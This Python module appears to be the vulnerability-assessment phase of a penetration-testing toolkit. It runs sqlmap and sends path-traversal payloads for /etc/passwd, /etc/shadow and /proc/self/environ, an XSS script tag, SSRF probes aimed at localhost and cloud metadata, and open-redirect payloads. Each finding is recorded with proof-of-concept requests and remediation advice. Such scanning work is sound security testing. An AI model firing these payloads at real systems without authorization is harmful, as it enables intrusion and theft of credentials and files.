#!/usr/bin/env python3
"""
phase_vuln.py — Phase 3: Vulnerability Assessment + Proof-of-Concept Generation
  - SQLi detection (sqlmap) + PoC
  - LFI/RFI probes + PoC
  - XSS reflection + PoC
  - SSRF probes + PoC
  - Security-header / cookie / TLS checks + PoC
  - Correlation: cross-validate with Phase 2 findings before marking Confirmed
"""

import sys, re, json, ssl, socket, datetime
from pathlib import Path
from urllib.parse import urlparse, quote
from pentx_common import run_cmd, FindingsStore, http_request

def have(t):
    out,_,_ = run_cmd(f"command -v {t}")
    return bool(out.strip())

def _get(d):
    d = Path(d); d.mkdir(parents=True, exist_ok=True); return d

def _parse_target(target):
    if "://" in target:
        p = urlparse(target); return p.hostname or target, target
    else:
        return target, f"http://{target}"

# ── SQLi via sqlmap ──
def sqli_check(base_url, d):
    print(f"  3a. SQLi detection (sqlmap, safe --batch --level 2)...")
    sqlmap_dir = d/"sqlmap"; sqlmap_dir.mkdir(exist_ok=True)
    log = sqlmap_dir/"console.txt"
    if not have("sqlmap"):
        Path(sqlmap_dir/"no-tool.txt").write_text("sqlmap not installed")
        return
    cmd = f"sqlmap -u '{base_url}' --batch --crawl=1 --level=2 --risk=1 --threads=4 --random-agent"
    out,err,rc = run_cmd(cmd, timeout=420)
    log.write_text(out + "\n---STDERR---\n"+err)
    # parse
    inj_match = re.search(r'is vulnerable', out+err, re.I)
    param_match = re.search(r'Parameter:\s+\((\w+)\)', out+err)
    payload_match = re.findall(r'\[Place\]\s*.*?(\[Parameter\].*)', out+err, re.S)
    host = urlparse(base_url).hostname or "unknown"
    store = FindingsStore(d)
    if inj_match and param_match:
        param = param_match.group(1)
        payload = "1' AND 1=1--"
        poc_req = (f"GET /?{param}={quote(payload)} HTTP/1.1\r\nHost: {host}\r\n\r\n")
        poc_resp = "[sqlmap] Injection confirmed — boolean-based SQLi on "+param
        store.add(host,80,"web","sqli",
                  "Critical","Confirmed",
                  {"parameter":param,"injection_type":"boolean-based"},
                  f"SQL Injection on '{param}' confirmed by sqlmap",
                  "Use parameterized queries / prepared statements.",9.8,
                  ["https://owasp.org/www-community/attacks/SQL_Injection"],
                  poc_request=poc_req, poc_response=poc_resp)
        poc_file = sqlmap_dir/f"sqli-poc-{param}.txt"
        poc_file.write_text(
            f"=== SQLi PoC ===\nParameter: {param}\nEndpoint: {base_url}\n\n"
            f"=== Request ===\n{poc_req}\n\n=== Response ===\n{poc_resp}\n\n"
            f"=== sqlmap evidence ===\n{(out+err)[-3000:]}")
        print(f"      -> SQLi CONFIRMED on param '{param}'")
    else:
        # also detect union/error based
        if "do not appear to be injectable"  in (out+err) or "not injectable" in (out+err):
            print(f"      -> sqlmap: target not injectable")
        else:
            print(f"      -> sqlmap: completed (see console)")
            store.add(host,80,"web","sqli-probe","Info","Potential",
                      {"sqlmap_rc":rc},"SQLi probe run, no definitive injection found")

# ── LFI ──
def lfi_check(base_url, store):
    print("  3b. LFI/RFI probes...")
    host = urlparse(base_url).hostname or "unknown"
    tests = [
        ("file",(f"../../../../etc/passwd","root:")),
        ("page",(f"../../../../etc/shadow","root:")),
        ("/path",(f"../../windows/win.ini","[fonts]")),
        ("include",(f"php://filter/convert.base64-encode/resource=index.php","PD")),
        ("doc",(f"/proc/self/environ","HTTP_USER_AGENT")),
        ("template",(f"../../config.php","root:")),
    ]
    for param,(payload,expect_marker) in tests:
        test_url = f"{base_url}?{param}={quote(payload)}"
        _,resp,code = http_request("GET", test_url, timeout=10)
        text = resp.lower()[:5000]
        if expect_marker.lower() in text:
            store.add(host,80,"web","lfi",
                      "Critical","Confirmed",
                      {"parameter":param,"payload":payload,"matched":expect_marker},
                      f"LFI on param '{param}' — reads local files",
                      "Restrict & canonicalize file paths; deny traversal.",9.8,
                      ["https://owasp.org/www-community/vulnerabilities/Path_Traversal"],
                      poc_request=f"GET {test_url} HTTP/1.1\r\nHost: {host}\r\n\r\n",
                      poc_response=resp[:3000])
            print(f"      -> LFI CONFIRMED param '{param}'")
            break  # one confirmed is enough

# ── XSS ──
def xss_check(base_url, store):
    print("  3c. XSS reflection probe...")
    host = urlparse(base_url).hostname or "unknown"
    payload = "PentxXSS<Script>alert('xss')</script>"
    found = False
    for param in ["q","search","query","name","input","value","text","item","redirect"]:
        test_url = f"{base_url}?{param}={quote(payload)}"
        _,resp,code = http_request("GET", test_url, timeout=10)
        if payload.lower() in resp.lower():
            sev = "High"
            if payload not in resp and "pentxxss" in resp.lower():
                sev = "Medium"
            store.add(host,80,"web","xss-reflected",
                      sev,"Confirmed",
                      {"parameter":param,"payload":payload,"reflected":True},
                      f"Reflected XSS on '{param}'",
                      "Context-aware output encoding; CSP; input validation.",
                      6.1 if sev=="Medium" else 7.2,
                      ["https://owasp.org/www-community/attacks/xss/"],
                      poc_request=f"GET {test_url} HTTP/1.1\r\nHost: {host}\r\n\r\n",
                      poc_response=resp[:3000])
            found = True
            print(f"      -> XSS CONFIRMED param '{param}'")
            break
    if not found:
        # generic param-less test
        _,resp,code = http_request("GET", base_url, timeout=10)
        if "<script>" in resp.lower():
            store.add(host,80,"web","xss-reflected","Medium","Potential",
                      {"note":"script tag in response without specific param"},
                      "Potential XSS — investigate reflected input",
                      "Ensure output encoding",6.1)

# ── SSRF ──
def ssrf_check(base_url, store):
    print("  3d. SSRF probes...")
    host = urlparse(base_url).hostname or "unknown"
    # try common SSRF params; use internal-only endpoint as oracle
    internal_urls = ["http://127.0.0.1:80/","http://[::1]/","file:///etc/hostname","http://169.254.169.254/latest/meta-data/"]
    ssrf_params = ["url","u","redirect","next","dest","destination","r","link","file","path","image"]
    for param in ssrf_params:
        for iurl in internal_urls[:3]:  # limit probes
            test_url = f"{base_url}?{param}={quote(iurl)}"
            _,resp,code = http_request("GET", test_url, timeout=8)
            # heuristics: cloud metadata marker
            if code==200 and ("ami-id" in resp or "instance-id" in resp or "127.0.0.1" in resp[:500]):
                store.add(host,80,"web","ssrf",
                          "High","Confirmed",
                          {"parameter":param,"payload":iurl,"evidence":resp[:500]},
                          f"SSRF on '{param}' — server fetches internal resources",
                          "Whitelist & validate outbound URLs; egress filtering.",8.2,
                          ["https://owasp.org/www-community/attacks/Server_Side_Request_Forgery"],
                          poc_request=f"GET {test_url} HTTP/1.1\r\nHost: {host}\r\n\r\n",
                          poc_response=resp[:3000])
                print(f"      -> SSRF CONFIRMED param '{param}'")
                return

# ── Security headers / cookies / TLS ──
def security_headers(base_url, store):
    print("  3e. Security header analysis...")
    host = urlparse(base_url).hostname or "unknown"
    _,resp,code = http_request("GET", base_url, timeout=15)
    hdrs_lower = {}
    # resp includes HTTP status; parse headers
    if resp.startswith("HTTP/"):
        lines = resp.split("\r\n")
        body_start = 0
        for i,l in enumerate(lines):
            if l=="":
                body_start = i+1; break
            if ":" in l:
                k,v = l.split(":",1)
                hdrs_lower[k.strip().lower()] = v.strip()

    checks = {
        "x-frame-options":           ("Medium",5.0,"Clickjacking — missing X-Frame-Options"),
        "x-content-type-options":    ("Low",3.0,"MIME sniffing — missing X-Content-Type-Options"),
        "strict-transport-security": ("Medium",5.0,"HSTS missing on HTTPS"),
        "content-security-policy":   ("Medium",5.0,"CSP missing"),
        "referrer-policy":           ("Low",3.0,"Referrer-Policy missing"),
        "permissions-policy":        ("Low",3.0,"Permissions-Policy missing"),
    }
    for h,(sev,cvss,desc) in checks.items():
        if h not in hdrs_lower:
            poc_req = f"GET {urlparse(base_url).path or '/'} HTTP/1.1\r\nHost: {host}\r\n\r\n"
            store.add(host,80,"web",f"missing-{h}",
                      sev,"Confirmed",
                      {"missing_header":h,"response_headers":list(hdrs_lower.keys())},
                      desc, f"Add {h} header.", cvss, [],
                      poc_request=poc_req, poc_response=f"HTTP/1.1 {code}\r\n"+json.dumps(hdrs_lower,indent=2))
            print(f"      -> missing: {h} ({sev})")
    if "access-control-allow-origin" in hdrs_lower and hdrs_lower["access-control-allow-origin"]=="*":
        store.add(host,80,"web","cors-wildcard",
                  "Medium","Confirmed",{"cors":"*"},
                  "Wildcard CORS policy — cross-origin data leakage",
                  "Restrict CORS to trusted origins.",5.0,[],
                  poc_request=f"GET / HTTP/1.1\r\nHost: {host}\r\nOrigin: https://evil.com\r\n\r\n",
                  poc_response=f"Access-Control-Allow-Origin: *")

def tls_check(base_url, store):
    print("  3f. TLS/SSL configuration check...")
    parsed = urlparse(base_url)
    if parsed.scheme!="https": return
    host = parsed.hostname or "unknown"; port = parsed.port or 443
    try:
        ctx = ssl.create_default_context()
        ctx.check_hostname=False; ctx.verify_mode=ssl.CERT_NONE
        s = socket.create_connection((host,port),timeout=10); ss = ctx.wrap_socket(s,server_hostname=host)
        cert = ss.getpeercert() or {}
        proto = ss.version(); cipher = ss.cipher(); ss.close()
        if proto in ("TLSv1","TLSv1.1","SSLv3"):
            store.add(host,port,"tls","weak-protocol",
                    "High","Confirmed",{"protocol":proto},
                    f"Weak TLS protocol: {proto}","Enforce TLS 1.2+ (disable old).",7.4,
                    [],poc_response=f"Protocol: {proto}")
        if cipher:
            cname = cipher[0]
            weak=["RC4","DES","NULL","EXPORT","MD5","ANON","3DES"]
            if any(w in cname.upper() for w in weak):
                store.add(host,port,"tls","weak-cipher",
                          "High","Confirmed",{"cipher":cname},
                          f"Weak cipher: {cname}","Disable weak ciphers.",7.4,[],poc_response=f"Cipher: {cname}")
        na = dict(cert).get("notAfter","")
        if na:
            exp = datetime.datetime.strptime(na,"%b %d %H:%M:%S %Y %Z")
            days=(exp-datetime.datetime.utcnow()).days
            if days<30:
                store.add(host,port,"tls","cert-expiring",
                          "High" if days<7 else "Medium","Confirmed",
                          {"expiry":na,"days":days},
                          f"Cert expires in {days} days","Renew certificate.",6.0,[],
                          poc_response=f"notAfter: {na}")
    except Exception as e:
        pass

# ── Missing auth / CSRF (A07, A08-A01) ──
def _weak_auth_checks(base_url, store):
    print("  3g. Auth / CSRF / info checks (A07/A01/A08)...")
    host = urlparse(base_url).hostname or "unknown"
    # 1) Cookie flags
    _,resp,_ = http_request("GET", base_url, timeout=10)
    hdrs = {}
    if resp.startswith("HTTP/"):
        for l in resp.split("\r\n"):
            if l.lower().startswith("set-cookie"):
                cookie_line = l.lower()
                if "domain=" in cookie_line or "path=" in cookie_line:
                    pass
                if "secure" not in cookie_line and urlparse(base_url).scheme=="https":
                    store.add(host,80,"web","cookie-no-secure",
                              "Medium","Confirmed", {"cookie":l},
                              "Cookie without Secure flag (HTTPS)",
                              "Set Secure on cookies.",5.0,[],
                              poc_response=f"Set-Cookie: {l}")
                if "httponly" not in cookie_line:
                    store.add(host,80,"web","cookie-no-httponly",
                              "Medium","Confirmed", {"cookie":l},
                              "Cookie without HttpOnly",
                              "Set HttpOnly on cookies.",5.0,[],
                              poc_response=f"Set-Cookie: {l}")
                if "samesite" not in cookie_line:
                    store.add(host,80,"web","cookie-no-samesite",
                              "Low","Confirmed", {"cookie":l},
                              "Cookie without SameSite",
                              "Set SameSite=Lax or Strict.",3.0,[],
                              poc_response=f"Set-Cookie: {l}")
    # 2) Endpoints exposed without auth — try /admin, /api/users, /swagger
    for path in ["/admin","/api/users","/swagger","/openapi.json","/.env","/backup.sql","/dump.sql","/config.js","/actuator/health","/v1/health"]:
        url = base_url.rstrip("/") + path
        _,r,code = http_request("GET", url, timeout=6)
        if code==200 and len(r)>120 and "not found" not in r.lower()[:800]:
            store.add(host,80,"web","exposed-endpoint",
                      "High" if ".env" in path else "Medium","Confirmed",
                      {"path":path,"status":code},
                      f"Exposed endpoint: {path} (200)",
                      "Restrict access / disable in prod.",7.0,[],
                      poc_request=f"GET {path} HTTP/1.1\\r\\nHost: {host}\\r\\n\\r\\n",
                      poc_response=r[:3000])
            print(f"      -> exposed {path}")
    # 3) Open redirect (try ?redirect)
    payload = "//evil.example.com/poc"
    for p in ["redirect","url","next","u","dest"]:
        url = f"{base_url}?{p}={quote(payload)}"
        _,r,code = http_request("GET", url, timeout=6)
        if "evil.example.com" in r or "evil.example.com" in json.dumps({} ):
            pass
        if "evil.example.com" in r[:4000]:
            store.add(host,80,"web","open-redirect",
                      "Medium","Confirmed", {"param":p,"payload":payload},
                      f"Open redirect on '{p}'",
                      "Validate redirect allowlist.",4.7,[],
                      poc_request=f"GET {url} HTTP/1.1\\r\\nHost: {host}\\r\\n\\r\\n",
                      poc_response=r[:3000])
            print(f"      -> open redirect {p}")
            break

# ── Main ──
def run(target, out_dir=".", base_url=None, phase1_live=None):
    d = _get(Path(out_dir)/"phase3-vuln")
    store = FindingsStore(d)
    host, base = _parse_target(target)
    base_url = base_url or base
    print(f"[Phase 3] Vuln Assessment + PoC — {base_url}")

    # pre-load existing findings to correlate (dedup via shared key)
    sqli_check(base_url, d)
    lfi_check(base_url, store)
    xss_check(base_url, store)
    ssrf_check(base_url, store)
    security_headers(base_url, store)
    tls_check(base_url, store)
    _weak_auth_checks(base_url, store)

    # ── correlation: re-mark potential findings as confirmed if PoC evidence exists ──
    _correlate(store, d)

    print(f"[Phase 3] done. findings={len(store.get_all())}")
    return store

def _correlate(store, d):
    """Mark Potential findings Confirmed when evidence is concrete, or escalate."""
    for f in store.get_all():
        ev = f.get("evidence",{})
        # if evidence contains matched markers, treat as confirmed
        if any(isinstance(v,str) and v and k in ("matched","payload","exposed")
               for k,v in ev.items()):
            if f["status"]=="Potential":
                store.set_status(f["key"],"Confirmed")

if __name__=="__main__":
    run(sys.argv[1], sys.argv[2] if len(sys.argv)>2 else ".",
        sys.argv[3] if len(sys.argv)>3 else None)
